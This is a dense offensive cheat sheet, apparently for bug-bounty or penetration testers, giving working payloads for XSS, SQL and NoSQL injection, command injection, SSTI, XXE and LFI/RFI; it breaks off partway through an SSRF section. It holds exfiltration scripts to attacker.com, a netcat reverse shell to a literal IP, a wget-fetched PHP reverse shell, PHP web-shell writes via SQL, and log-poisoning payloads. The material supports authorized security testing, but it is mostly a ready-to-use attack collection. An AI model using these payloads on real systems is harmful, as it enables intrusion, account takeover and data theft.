# Web Injection & Request-Level Attacks — Operator Reference

A dense field reference for client-side injection, server-side injection, and request/header-level attacks against web targets. Covers detection, payloads, bypass strings, tool commands, and exploitation/escalation chains for each class. Read this when hunting any injection or request-manipulation surface — reflected/stored input, template sinks, XML/file parsers, URL fetchers, proxied path segments, auth/state-changing flows, or client-side URL construction.

## Contents

- **Client-Side Injection** — XSS / HTML injection; Self-XSS → exploitable (CSRF-login, fetchLater, SOME, CORS→ATO); XSSI; postMessage; IDN homograph
- **Server-Side Injection** — SQLi; SQL → RCE; NoSQL injection; OS command injection; SSTI; RCE escalation checklist
- **XML / File / Fetch** — XXE; LFI / RFI; SSRF; secondary-context (reverse-proxy) attacks; URL-filter bypass; DNS rebinding
- **Request-Level Attacks** — CSRF; CORS; CRLF; Host header; HTTP request smuggling; open redirect; correlation-header injection; CSPT / CSPT2CSRF

---

# Client-Side Injection

## XSS / HTML Injection

Reflected scripts run in the victim's browser, abusing site↔user trust to exfil data or alter the page.

### Finding reflection points
- Harvest URLs + grep reflected params: `gau` piped into `kxss`.
- Param discovery: Burp **Param-Miner**, **Arjun**.
- Test every feature systematically — search, profile fields, error pages, headers.

### HTML injection escalation (no JS needed)
- Open redirect via anchor tag or `<meta http-equiv=refresh>`.
- Cookie manipulation with injected `Set-Cookie`-style markup.
- Form hijacking — inject a `<form>` whose `action` points to attacker server to steal creds.
- CSS abuse for hidden data exfiltration (attribute-selector leak).

### XSS without event handlers
Useful when `on*` handlers are filtered:
```
href=javascript:        (in <a>)
formaction=javascript:  (in form-associated buttons)
data=                   (object/embed)
srcdoc=                 (iframe)
xlink:href=             (SVG context)
```
Plus "agnostic" cross-browser event handlers: `onclick`, `onmouseover`, `onerror`, `onload`, etc.

### Chaining XSS to bigger impact
- **Self-XSS + CORS misconfig → account takeover** (see Self-XSS section).
- **XSS → CSRF**: read the page's CSRF token then auto-submit a state-changing form.
- **XSS → LFI**: `XMLHttpRequest` to `file://` URLs.
- **XSS → SSRF**: inject iframe/image tags pointing at internal resources.

### Blind XSS
- Use callback collectors (`xss.report`, **XSS Hunter**) to confirm execution in backend/admin contexts.

### WAF bypass
- Unicode and hex encoding of payloads.
- Whitespace variation in tags/attributes; case manipulation in `<script>`.
- Recursive-filter exploitation (e.g. `<scr<script>ipt>`).
- Vendor-specific polyglots (Imperva, ModSecurity, Akamai, etc.).

### Mitigation
- Encode output: PHP `htmlentities()` converts `"`, `<`, `>` to entities.
```php
<?php
$txt = '"><script>alert(0)</script>';
echo htmlentities("I love $txt!");
?>
```

---

## Self-XSS → Exploitable XSS Bypass

Self-XSS (only fires in attacker's own session/dashboard) escalated to impact victims.

### CSRF-in-login pivot
- Find CSRF in the login flow → force the victim to log into the **attacker's** account → the attacker's stored self-XSS payload now executes in the victim's browser.

### fetchLater()
- New primitive to make self-XSS impactful (Slonser research: "make self-XSS great again").
- Refs: blog.slonser.info/posts/make-self-xss-great-again/ , X threads @ctbbpodcast/1940085637912186998 , @Ahmex000/1940537438512013645.

### SOME — Same-Origin Method Execution
Goal: leak sensitive data (e.g. API key from `/api/me`) by chaining `window.opener` across same-origin windows. Host exploit on `attacker.com`.

Step 1 — Confirm self-XSS in profile name:
```html
<script>alert(1)</script>
```
Step 2 — Parent page A (`exploit.html` on attacker.com) opens the XSS child then navigates parent to the sensitive endpoint:
```html
<script>
  window.open('https://target.com/dashboard');        // child: triggers self-XSS
  window.location.href = 'https://target.com/api/me';  // load API key in parent
</script>
```
Step 3 — Child payload B (injected via self-XSS) — CSRF-login then steal parent body via opener (100–200 ms delay):
```html
<script>
setTimeout(() => {
  document.forms[0].submit();  // optional CSRF login to attacker acct
  fetch('https://attacker.com/leak?data=' + btoa(window.opener.document.body.innerHTML));
}, 200);
</script>
```
Step 4 — Victim visits `attacker.com/exploit.html`; A opens B (XSS fires) → A loads `/api/me` → B exfils base64.
Step 5 — Multi-step confirmations: spawn a 3rd window to chain clicks:
```html
let w3 = window.open('https://target.com/dummy');     // in A
// in B step1:  window.opener.clickBtn()
// in w3 payload: setTimeout(() => window.opener.confirmClick(), 300);
```
- Same-origin only. Scan for JSONP callbacks with Burp / SOMEtime plugin. Mitigation: static callbacks, no JSONP.

### CORS + Self-XSS → ATO checklist
1. Confirm self-XSS.
2. Check CORS misconfig:
```bash
cat corstexturl.txt | CorsMe
# or
cat corstexturl.txt | soru -u | anew | while read host; do \
  curl -s --path-as-is --insecure -H "Origin: test.com" "$host" \
  | grep -qs "Access-control-allow-origin: test.com" && echo "$host cors Vulnerable"; done
```
3. Replace XSS payload with a credentialed cross-origin read of an authenticated endpoint:
```javascript
function cors() {
  var xhttp = new XMLHttpRequest();
  xhttp.onreadystatechange = function() {
    if (this.status == 200) {
      alert(this.responseText);
      document.getElementById("demo").innerHTML = this.responseText;
    }
  };
  xhttp.open("GET", "https://www.attacker.com/api/account", true);
  xhttp.withCredentials = true;
  xhttp.send();
}
cors();
```
Refs: notifybugme.medium.com CORS+XSS ATO writeup.

---

## XSSI — Cross-Site Script Inclusion

Leaks sensitive data cross-domain (creds, tokens, cookies, session IDs, PII) because `<script>` tags are **exempt from the Same-Origin Policy**.

### Concept
- **Dynamic JavaScript**: a JS file whose body changes based on the user's session cookie. Detect by diffing the response **with vs. without** the session cookie — differing output = dynamic JS, candidate for XSSI.
- Detection tools: Burp plugin **DetectDynamicJS**, or manual diffing.

### Attack (JSONP-style leak)
Attacker hosts a page that defines the expected callback and includes the victim's dynamic JS via `<script src>`; the browser attaches the victim's cookies, so the sensitive data is handed to the attacker's callback:
```html
<html>
  <script>
    function abc(s) {
      alert(JSON.stringify(s));
    }
  </script>
  <script src="https://vulnsite.com/p/?showinfo=abc"></script>
</html>
```
- Deliver `https://attacker.com/index.html` to an authenticated victim → data exfils to attacker's log server.

### Remediation
1. Do not interpolate sensitive data into JS files.
2. Serve data via JSON URLs, not embedded in JS.
3. Avoid JSONP (loads as script element, bypasses SOP).
4. Use JSON/HTML content types (subject to SOP) for sensitive responses.

Reports: HackerOne #207266, #138270, #361951, #118631, #739737. Birsan PayPal-password writeup.

---

## postMessage Security

`postMessage()` enables controlled cross-origin window↔iframe/popup messaging without an HTTP request. Bugs arise from loose `targetOrigin` (send side) or missing/weak origin checks (receive side).

### API
```javascript
// sender
postMessage(message, targetOrigin, transfer);

// receiver
window.addEventListener("message", function(event) {
  // event.data   – payload (taint source)
  // event.origin – sender origin (must validate)
  // event.source – ref to sender window
}, false);
```
Secure receiver pattern — strict equality check:
```javascript
window.addEventListener("message", function(event) {
  if (event.origin !== "https://trusted-domain.com") return;
  event.source.postMessage("Message received", event.origin);
}, false);
```

### Enumeration / detection
- Global-search JS for: `postMessage(`, `addEventListener("message"`, `.on("message")`.
- Browser ext **MessPostage** highlights sent messages + where listeners are added.
- DevTools → Sources → **Global Listeners** → "messages" to view handlers.
- **Posta** — track/replay/exploit cross-document messages.
- **PMHook** — TamperMonkey lib, wraps `addEventListener` at page load, logs message handlers + received messages.

### Pitfall 1 — Wildcard `targetOrigin`
Sending with `*` lets any origin read the message if it controls the iframe location:
```javascript
parentWindow.postMessage({"user_email":"admin@bugbase.in"},"*");
```
Attacker steals it by re-pointing the embedded iframe to their domain:
```html
<iframe src="https://somewebsite.com"></iframe>
<script>
  setTimeout(() => { window.frames[0].location = "https://attacker.com/exploit.html"; }, 6000);
</script>
```

### Pitfall 2 — Missing/insufficient origin check → DOM XSS
Vulnerable receiver writes `event.data` into a sink with no origin validation:
```javascript
window.addEventListener('message', function (event) {
  const data = JSON.parse(event.data);
  document.getElementById("account-div").innerHTML = data.message; // XSS sink
});
```

### DOM XSS sinks reachable from `event.data`
`document.write` / `writeln`, `element.innerHTML` / `outerHTML`, `location` / `location.href` / `location.replace` / `window.open` (with `javascript:` or `data:` URI), jQuery `$(taint)` (e.g. `$("<svg onload=alert(123)>")`), `eval(taint)`, `ScriptElement.src/.text/.textContent/.innerText`, and `href`/`src` of SCRIPT/EMBED/OBJECT/A/IFRAME.

### Exploit via iframe `contentWindow`
```html
<iframe id="targetFrame" src="https://vulnerable-nodejs-app.com" style="display:none;"></iframe>
<button onclick="exploit()">Click to Exploit</button>
<script>
function exploit() {
  var payload = "<script>alert('XSS via postMessage')<\/script>";
  var iframe = document.getElementById('targetFrame').contentWindow;
  iframe.postMessage(payload, "*");
}
</script>
```

### Bypassing origin checks
- **`indexOf`**: `e.origin.indexOf("https://legitimate.com") !== -1` → bypass with subdomain `https://legitimate.com.attacker.site`.
- **`String.search(e.origin)`**: arg is treated as regex; `legit.matesite.com` — the unescaped `.` matches any char, so it matches `legitimatesite.com`.
- **`e.origin === window.origin`**: force both to `null` via sandboxed iframe `srcdoc` (no `allow-same-origin`):
```javascript
let f = document.createElement('iframe');
f.sandbox = 'allow-scripts allow-popups allow-top-navigation';
f.srcdoc = `
let w = open('https://so-xss.terjanq.me/iframe.php');
setTimeout(_ => {
  w.postMessage({type: "render", body: "<audio/src/onerror=\\"${payload}\\">"}, '*');
}, 1000);
`;
```
- **X-Frame-Options bypass**: can't iframe → open a new tab/window instead:
```javascript
var w = window.open("<url>");
setTimeout(function(){ w.postMessage('...', '*'); }, 2000);
```

### Regex-validation flaws
- **Unescaped dots**: `/^https*:\/\/(mail|www).google.com$/i` — the literal `.` matches any char → `http://mailXgoogle.com` passes. Same bug in auto-generated regex: `RegExp('^'+location.protocol+'//'+location.host+'$')` → `/^https:\/\/www.facebook.com$/`.
- **Missing `$` anchor**: `/^https*:\/\/(mail|www)\.google\.com/i` accepts any domain that *starts* with the value → `https://www.google.com.sec-1.com`. PMHook replay tool weaponizes this by opening `https://www.google.com.<attacker-domain>/`.
- Rule: always escape `.` and anchor with `$`.

### Client-side attacks (general)
- Study DOM-based attack methodology (PortSwigger Web Security Academy) and content-type / prototype-pollution research repos.
- GitBook tip: append `?ask=<question>` to any page, or `.md` for the Markdown version.

---

## IDN Homograph Attack

Exploits visually-similar Unicode characters (homoglyphs) across scripts to spoof domains/emails/usernames; punycode-encoded as `xn--`.

### Confusable characters
- Latin "a" U+0061 vs Cyrillic "а" U+0430.
- Latin O U+004F vs Greek Ο U+039F vs Cyrillic О U+041E.

| IDN (punycode) | Unicode display | Looks like |
| --- | --- | --- |
| xn--alixpress-d4a.com | aliéxpress.com | aliexpress.com |
| xn--go0gl-3we.fm | go0glе.fm | google.com |
| xn--mazon-wqa.com | ámazon.com | amazon.com |

### Checklist
- [ ] OAuth `redirect_uri` bypass via IDN homograph
- [ ] Bypass redirection filters
- [ ] Steal victim's password-reset token (see flow below)
- [ ] Password-reset link poisoning (Host header injection)
- [ ] File-name attacks
- [ ] Username attacks
- [ ] Account overwrite in email-change function
- [ ] 2FA bypass

### Reset-token theft flow
```
1. Burp Collaborator client > generate payload.
2. Sign up at target.com with email abc@gmail.com.<collab-payload>.
3. If email confirmation exists, link arrives in Collaborator > verify.
4. On password reset, enter abc@gmáil.com.<collab-payload>  (homograph 'á').
5. If vulnerable, reset link is sent to abc@xn--gmil-6na.com.<collab-payload>
   and lands in Collaborator (check To: header).
6. Change the password > access victim's account.
```

### Email-change account overwrite
```
Victim's Email:   victim@gmail.com
Attacker submits: victim@gmáil.com   (homograph normalizes/collides on victim)
```

### Tools
- ditto — github.com/evilsocket/ditto
- 0xacb.com/normalization_table/
- abnormalizer — github.com/JesseClarkND/abnormalizer
- irongeek.com homoglyph attack generator

---

# Server-Side Injection

## SQL Injection

### Methodology
- [ ] Burp Suite Active Scan + Agartha extension
- [ ] Collect all subdomains -> crawl -> `gf sqli urls >> sqli` -> `sqlmap -m sqli --dbs --batch`
- [ ] Dork for `.php` extensions / likely-vulnerable paths -> `Arjun` (param mining) -> `sqlmap`

### Top features vulnerable to SQLi (where to look)
- **ID-based parameters (most common)** — `id=`, profile-view-by-ID, order-status lookup
- **Authentication/Login** — username/email field, password field, remember-me cookie, session tokens, OAuth callback params, 2FA/MFA endpoints
- **Search** — main search input, search API, advanced filters, autocomplete/typeahead, filter/sort params, product search
- **Account recovery** — forgot-password email input, reset link, account verification, username lookup
- **Admin/CMS panels**
- **E-commerce** — shopping cart, checkout, payment gateway callbacks, invoice generation, order-status lookup
- **User profile/settings** — edit-profile endpoints, settings, notification prefs
- **User content** — comments, reviews/ratings, contact forms, support tickets
- **List/filter controls** — pagination (`page=`), sorting (`sort=`), category dropdowns, date-range filters

### Time-based / blind SQLi payloads
Inject in quoted/unquoted/paren contexts (`'`, `"`, `)`, `))`, etc.). MySQL `SLEEP()`/`BENCHMARK()`, MSSQL `WAITFOR DELAY`, PostgreSQL `pg_sleep()`, SQLite `RANDOMBLOB`.
```sql
sleep(5)#
'XOR(if(now()=sysdate(),sleep(33),0))OR'
1 or sleep(5)#       " or sleep(5)#       ' or sleep(5)#
" or sleep(5)="      ' or sleep(5)='
1) or sleep(5)#      ") or sleep(5)="     ') or sleep(5)='
1)) or sleep(5)#     ")) or sleep(5)="    ')) or sleep(5)='
;waitfor delay '0:0:5'--      ');waitfor delay '0:0:5'--      ");waitfor delay '0:0:5'--
benchmark(10000000,MD5(1))#   1 or benchmark(10000000,MD5(1))#
pg_sleep(5)--                 1 or pg_sleep(5)--
AND (SELECT * FROM (SELECT(SLEEP(5)))bAKL) AND 'vRxe'='vRxe
AND (SELECT * FROM (SELECT(SLEEP(5)))nQIP)--
AnD SLEEP(5)        &&SLEEP(5)        ' AnD SLEEP(5) ANd '1        '&&SLEEP(5)&&'1
ORDER BY SLEEP(5)#
(SELECT * FROM (SELECT(SLEEP(5)))ecMj)#
+benchmark(3200,SHA1(1))+'        + SLEEP(10) + '
14)%20AND%20(SELECT%207415%20FROM%20(SELECT(SLEEP(10)))CwkU)%20AND%20(7515=7515
-- SQLite CPU-burn (no sleep fn):
RANDOMBLOB(1000000000/2)
AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))
SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/
```

### Notable HackerOne SQLi reports (impact reference)
- Time-based SQLi city-mobil.ru (Mail.ru) — $15,000; `report_xml.php` countryFilter[] (Valve) — $25,000
- Razer txid/orderid/period-hour params — recurring $2k–$4k; **bypassing signature validation** on TransID (easy2pay/fortumo)
- SQLi → RCE chains: contactws.contact-sys.com (QIWI); Blind SQLi → RCE from unauth test API (Starbucks)
- SQLi via **cookie parameter** (MTN); **User-Agent** header (data.gov); **GraphQL** endpoint `embedded_submission_form_uuid` (HackerOne)
- Takeaway: test headers (UA, Cookie), GraphQL args, and signature-"protected" payment params

---

## SQL → RCE

### MySQL
- **`INTO OUTFILE` web-shell write** — needs `FILE` priv + web-writable dir:
```sql
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';
-- then: http://target.com/shell.php?cmd=whoami
```
- **`LOAD_FILE()` read** — needs file-read; not direct RCE but leaks creds/`/etc/passwd`:
```sql
SELECT LOAD_FILE('/etc/passwd');
```

### MSSQL
- **`xp_cmdshell`** (disabled by default; re-enable if admin):
```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```
- **`sp_OACreate` COM objects** (OLE Automation):
```sql
DECLARE @shell INT;
EXEC sp_OACreate 'WScript.Shell', @shell OUTPUT;
EXEC sp_OAMethod @shell, 'Run', NULL, 'cmd.exe /c whoami';
```
- **Linked servers** — execute on remote linked server:
```sql
EXEC('master..xp_cmdshell ''whoami''') AT [linked_server_name];
```

### PostgreSQL
- **`COPY TO` web-shell write** (file-write + web dir):
```sql
COPY (SELECT '<?php system($_GET["cmd"]); ?>') TO '/var/www/html/shell.php';
```
- **`COPY ... FROM PROGRAM`** — direct command execution:
```sql
COPY test_table FROM PROGRAM 'id';
```
- **User-Defined Functions (UDF)** in C/PL-pgSQL for command exec / file read (`pg_read_file`).

| DB | Method | Condition |
|----|--------|-----------|
| MySQL | INTO OUTFILE / LOAD_FILE() | `FILE` priv, write/read perms |
| MSSQL | xp_cmdshell / sp_OACreate / linked servers | proc enabled / admin / linked srv |
| PostgreSQL | COPY TO·FROM / UDF / COPY PROGRAM | FS write / create-UDF / libpq |

General SQLi→RCE: see PayloadsAllTheThings SQL Injection#shell.

---

## NoSQL Injection

Differs from SQLi: NoSQL uses JSON/operator queries (e.g. MongoDB `db.users.find({user: username, pass: password})` — no quotes). Injection can occur at app layer, not just DB engine.

### Syntax-injection test cases
- Fuzz string: `'"{;$Foo}$Foo \xYZ`
- Single char to probe parsing: `'`
- False vs true condition (boolean oracle): `' && 0 && 'x` vs `' && 1 && 'x`
- Always-true override (URL-encoded `'||1||'`): `'%27%7c%7c%31%7c%7c%27`

### Operator-injection test cases
- Inject operators via JSON/URL params:
```json
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
```
- Extract via `$regex`: `{"username":"admin","password":{"$regex":"^.*"}}`
- Field-name probing: `admin' && this.username!='` (exists) vs `admin' && this.foo!='` (no field)
- `$where` JS execution: `"$where":"Object.keys(this)[0].match('^.{0}a.*')"`
- Timing-based JS:
```js
admin'+function(x){var waitTill=new Date(new Date().getTime()+5000);while((x.password[0]==="a") && waitTill>new Date()){};}(this)+'
```

### Auth-bypass payloads
```text
# URL form
username[$ne]=toto&password[$ne]=toto
username[$regex]=.*&password[$regex]=.*
username[$exists]=true&password[$exists]=true
# JSON form
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$gt": undefined}, "password": {"$gt": undefined}}
{"username": {"$gt":""}, "password": {"$gt":""}}
{"username":{"$in":["Admin","4dm1n","admin","root","administrator"]},"password":{"$gt":""}}
```

### Operator data-extraction (URL param form)
```text
username[$ne]=1&password[$ne]=1                      # not-equals
username[$regex]=^adm&password[$ne]=1               # regex brute-force a value
username[$regex]=.{25}&pass[$ne]=1                  # find length of a value
username[$ne]=admin&pass[$lt]=s                     # less-than, brute to enumerate
username[$ne]=admin&pass[$gt]=s                     # greater-than
username[$nin][admin]=admin&username[$nin][test]=test&pass[$ne]=7
{ $where: "this.credits == this.debits" }           # $where → code exec
```

### Misc Mongo payloads
```text
' || 1==1//        ' || 1==1%00        {$gt: ''}        [$ne]=1
';sleep(5000);     ';it=new Date();do{pt=new Date();}while(pt-it<5000);
' && this.password.match(/.*/)//+%00
', $where: '1 == 1        $where: '1 == 1'
```
Guidelines: customize per-context, URL-encode payloads, watch responses for error/behavior deltas.

---

## OS Command Injection

Depending on where input lands, **terminate the quoted context** (`"`/`'`) before commands.

### Separators — Unix + Windows
```bash
ls||id        # execute both (OR)
ls|id         # pipe — execute both
ls&&id        # 2nd if 1st succeeds
ls&id         # both, only 2nd output visible
ls %0A id     # newline — execute both (RECOMMENDED)
```

### Unix-only
```bash
`ls`          # backticks
$(ls)         # command substitution
ls; id        # ; chain
ls${LS_COLORS:10:1}${IFS}id   # space-less / IFS bypass
```

### Interesting (not exec, but useful)
```bash
> /var/www/html/out.txt   # redirect output to file
< /etc/passwd             # send input to command
```

### Exploit examples
```bash
vuln=127.0.0.1 %0a wget https://web.es/reverse.txt -O /tmp/reverse.php %0a php /tmp/reverse.php
vuln=127.0.0.1%0anohup nc -e /bin/bash 51.15.192.49 80
vuln=echo PAYLOAD > /tmp/pay.txt; cat /tmp/pay.txt | base64 -d > /tmp/pay; chmod 744 /tmp/pay; /tmp/pay
```

### Top RCE-prone parameters
```text
cmd exec command execute ping query jump code reg do func arg option
load process step read function req feature exe module payload run print
```

### Blind techniques
- [ ] Time delays (`sleep`, `ping -c`)
- [ ] Output redirection to web-reachable file
- [ ] Out-of-band (OOB) interaction (DNS/HTTP callback)
- [ ] OOB data exfiltration (encode output into DNS subdomain)

---

## SSTI (Server-Side Template Injection)

Occurs when user input is **concatenated into a template** rather than passed as data. e.g. vulnerable: `$twig->render("Dear " . $_GET['name'])`; safe: passing `name` as a data param. Privileged custom-template features are intentional-but-risky surfaces.

### Detect — fuzz with special chars
```text
${{<%[%'"}}%\.,
```

### Identify — engine-fingerprint probes (which one evaluates?)
```text
}}{{7*7}}     {{7*7}}        → 49  (Jinja2/Twig)
${7*7}                       → 49  (Freemarker/some)
<%= 7*7 %>                   → 49  (ERB/Ruby)
${{7*7}}                     → 49
#{7*7}                       → 49
{{fuzzer}} / ${fuzzer} / ${{fuzzer}} / ${foobar}   # reflection check
```
Note: `{{7*7}}` may only evaluate after a second GET / different function — output not always reflected where injected.

### Exploit per engine
```text
# ERB (Ruby)
<%= system("rm /home/carlos/morale.txt") %>
# Jinja2 / Python code context
user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
# Freemarker
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }
# Django info-disclosure
{{settings.SECRET_KEY}}
```

### Tooling — SSTImap
```bash
python /opt/SSTImap/sstimap.py --engine erb -u 'https://TARGET.net/?message=...' --os-cmd "cat /home/carlos/secret"
python /opt/SSTImap/sstimap.py -u 'https://TARGET.net/product/template?productId=1' \
  --cookie 'session=Stolen' --method POST --marker fuzzer \
  --data 'csrf=Valid&template=fuzzer&template-action=preview' --engine Freemarker --os-cmd 'cat /home/carlos/secret'
```
Also: `tplmap` (RCE automation). Common sinks: email templates, PDF/report generators, CMS preview, error pages with user input.

---

## RCE Checklist (escalation paths)

- [ ] **SSRF → RCE** — hit internal services (e.g. MySQL) with Gopher payloads via **Gopherus**
- [ ] **File upload → RCE** — upload malicious file for reverse shell
- [ ] **Dependency confusion** — register public packages matching internal names (**confused**)
- [ ] **SSTI → RCE** — automate with **tplmap**
- [ ] **SQLi → RCE** — write arbitrary files (PayloadsAllTheThings SQL Injection#shell)
- [ ] **LaTeX injection → RCE** — test web-based LaTeX compilers for command execution
- [ ] **LFI → RCE** — `/proc/self/fd`, log poisoning, etc.; automate with **liffy**
- [ ] **Insecure deserialization → RCE** — OWASP Deserialization Cheat Sheet; Burp **Java Deserialization Scanner**

### High-value RCE report patterns (HackerOne)
- Steam client buffer-overflow RCE (Valve) $18k; Pre-auth RCE Twitter VPN $20,160; npm misconfig RCE (PayPal) $30k; GitLab RCE up to $33,510
- Recurring chains: ImageMagick/ImageTragick, Flask/Jinja SSTI, SSRF→RCE, deserialization, Jenkins compromise, path-traversal escalation, OTP brute → ATO, helpdesk RCE chains

---

# XML / File / Fetch

## XXE (XML External Entity)

Triggers: file read, SSRF, blind OOB exfil, error-based extraction, DoS. Hunt by switching `Content-Type` to XML, file-upload formats that contain XML (docx/xlsx/pdf/svg/zip — unzip & inject), RSS feeds, SOAP, SSO/SAML.

### Core payloads
```xml
<!-- Private entity (proves entity processing) -->
<?xml version="1.0" ?>
<!DOCTYPE data [<!ELEMENT data ANY ><!ENTITY cat "Tom">]>
<Contact><lastName>&cat;</lastName><firstName>Jerry</firstName></Contact>
```
```xml
<!-- File disclosure -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ELEMENT foo (#ANY)><!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>
```
```xml
<!-- SSRF -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "https://www.example.com/text.txt">]><foo>&xxe;</foo>
```
```xml
<!-- Blind/OOB inline -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">
<!ENTITY blind SYSTEM "https://www.example.com/?%xxe;">]><foo>&blind;</foo>
```
```xml
<!-- billion laughs / XML bomb DoS -->
<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol1 "&lol;&lol;&lol;...">
... up to <!ENTITY lol9 "&lol8;...&lol8;">]><lolz>&lol9;</lolz>
```

### Blind XXE — OOB exfil via external DTD
Host this DTD on attacker server; entity-in-entity escaping (`&#x25;` = `%`):
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://COLLABORATOR/?x=%file;'>">
%eval;
%exfil;
```
```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

### Error-based / CDATA extraction (multiline files)
```xml
<!DOCTYPE data [
<!ENTITY % start "<![CDATA[">
<!ENTITY % file SYSTEM "file:///var/www/html/myapp/WEB-INF/web.xml">
<!ENTITY % end "]]>">
<!ENTITY % dtd SYSTEM "http://192.168.1.5:8000/wrapper.dtd"> %dtd;]>
<Contact><lastName>&wrapper;</lastName><firstName>X</firstName></Contact>
```
External `wrapper.dtd`: `<!ENTITY wrapper "%start;%file;%end;">`

### Variant vectors
- **XInclude** (no DOCTYPE control): `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>` (URL-encode as needed).
- **SVG upload**: `<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///home/carlos/secret">]><svg ...><text x="0" y="16">&xxe;</text></svg>`
- **PHP access-control bypass via filter wrapper**: `<!ENTITY ac SYSTEM "php://filter/read=convert.base64-encode/resource=http://example.com/viewlog.php">`
- **SOAP**: wrap DOCTYPE+`%dtd;` inside `<![CDATA[...]]>` in `<soap:Body>`.

### Filter bypasses
```xml
<!entity ...>  /  <!EnTiTy ...>                            <!-- case -->
<!&#69;&#78;&#84;&#73;&#84;&#89; xxe SYSTEM "...">          <!-- decimal-encoded ENTITY -->
<!&#x45;&#x4E;&#x54;&#x49;&#x54;&#x59; xxe SYSTEM "...">    <!-- hex-encoded ENTITY -->
<!ENTITY xxe SYSTEM "data:text/plain;base64,L2V0Yy9wYXNzd2Q=">  <!-- base64 data URI -->
<!DOCTYPE foo [<!ENTITY % remote SYSTEM "http://attacker.com/external.dtd"> %remote;]> <!-- DTD chaining -->
```
**UTF-7 bypass** — `<?xml version="1.0" encoding="UTF-7"?>` then `+ADwAIQ-DOCTYPE foo...` style encoding.

### XXE → RCE (chaining only, env-dependent)
- **LFI→RCE via log poisoning**: read `file:///var/log/httpd/access.log` after injecting PHP into a header.
- **SSRF→RCE**: hit `http://169.254.169.254/latest/meta-data/` for creds, or internal admin/API.
- **Java/PHP deserialization** via XML object mapping.
- **PHP expect wrapper**: `expect://id`.
- **Shellshock** if vulnerable bash CGI reachable.

---

## LFI / RFI

Fuzz `?page=`/`?file=`/`?filename=` with [Wordlists/vulns/lfi.txt](https://github.com/h0tak88r/Wordlists/blob/master/vulns/lfi.txt). Root cause: unsanitized `include($_GET[...])`.

### Traversal & bypass strings
```
filename=....//....//....//etc/passwd          # nested ../ that survives single strip
..%252f..%252f..%252fetc/passwd                # double URL-encode
/var/www/images/../../../etc/passwd            # prefix-validation bypass (start-of-path check)
../../../etc/passwd%00.png                      # null byte (old PHP) to drop forced extension
?page=etc/passwd%00
?page=%252e%252e%252f
```

### Interesting files
```
/etc/issue /etc/passwd /etc/shadow /etc/group /etc/hosts /etc/motd
/etc/mysql/my.cnf
/proc/self/environ  /proc/version  /proc/cmdline
/proc/[PID]/fd/[FD]
```

### PHP wrappers
```
php://filter/read=string.rot13/resource=index.php
php://filter/convert.base64-encode/resource=index.php          # read source
pHp://FilTer/convert.base64-encode/resource=index.php          # case-insensitive
php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd   # chain compression
```
**ZIP wrapper RCE**:
```
echo '<?php system($_GET["cmd"]); ?>' > payload.php; zip payload.zip payload.php; mv payload.zip shell.jpg
?page=zip://shell.jpg%23payload.php
```
**RFI** (needs `allow_url_include=On`):
```
?page=http://evil.com/shell.txt        ?page=http://evil.com/shell.txt%00
?page=http:%252f%252fevil.com%252fshell.txt
?page=\\attacker.com\shared\mal.php
```
**data:// wrapper RCE** (base64 = `<?php system($_GET['cmd']);...?>`):
```
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4=
```
**expect wrapper**: `?page=php:expect://id` / `expect://ls`
**XSS via data wrapper**: `?page=data:application/x-httpd-php;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+`

### LFI → RCE techniques
- **/proc/self/environ**: inject PHP into `User-Agent`, include `../../../proc/self/environ`.
- **/proc/$PID/fd/$FD**: upload ~100 files, brute PID+FD.
- **Upload**: include uploaded file path (image metadata can hold payload while staying valid).
- **PHP sessions**: poison `/var/lib/php5/sess_<PHPSESSID>` then include it.
- **base64 filter ext-check bypass**: filter ignores non-b64 chars → end resource with `.php`.
- **pearcmd.php** (present in PHP docker images by default):
  ```
  GET /index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=phpinfo()?>+/tmp/hello.php
  ```
- Others: `PHP_SESSION_UPLOAD_PROGRESS` (sessions w/o auto_start), Nginx temp-file, segfault-keeps-tmp, Windows temp uploads, phpinfo()+file_uploads race, php filters chain to generate code without a file.

### Log poisoning (LFI→RCE)
```
# Apache — inject into User-Agent, then include access.log
curl "http://TARGET/" -H "User-Agent: <?php system(\$_GET['c']); ?>"
?file=../../../../../../var/log/apache2/access.log&c=id
# SSH — auth.log
ssh '<?php system($_GET["c"]);?>'@TARGET    →  include /var/log/auth.log&c=id
# SMTP — mail.log
telnet TARGET 25; RCPT TO:<?php system($_GET['c']); ?>  → include /var/log/mail.log&c=id
# vsftpd — inject PHP into FTP username → /var/log/vsftpd.log
# email — send PHP to /var/mail/<user> or /var/spool/mail/<user>
```
Log paths: `/var/log/{apache2,apache,nginx,httpd}/{access,error}.log`, `/usr/local/apache{,2}/log/error_log`.

---

## SSRF

### Localhost / internal IP representations
```
0   0.0.0.0   ::   ::1   0000   00000000        # all-zero forms
127.0.0.1  127.1  127.0.1.3  127.127.127.127  127.0.0.0   # 127/8 + short forms
2130706433        = 127.0.0.1   (decimal)
3232235521        = 192.168.0.1
017700000001      = 127.0.0.1   (octal)   0177.00.00.01
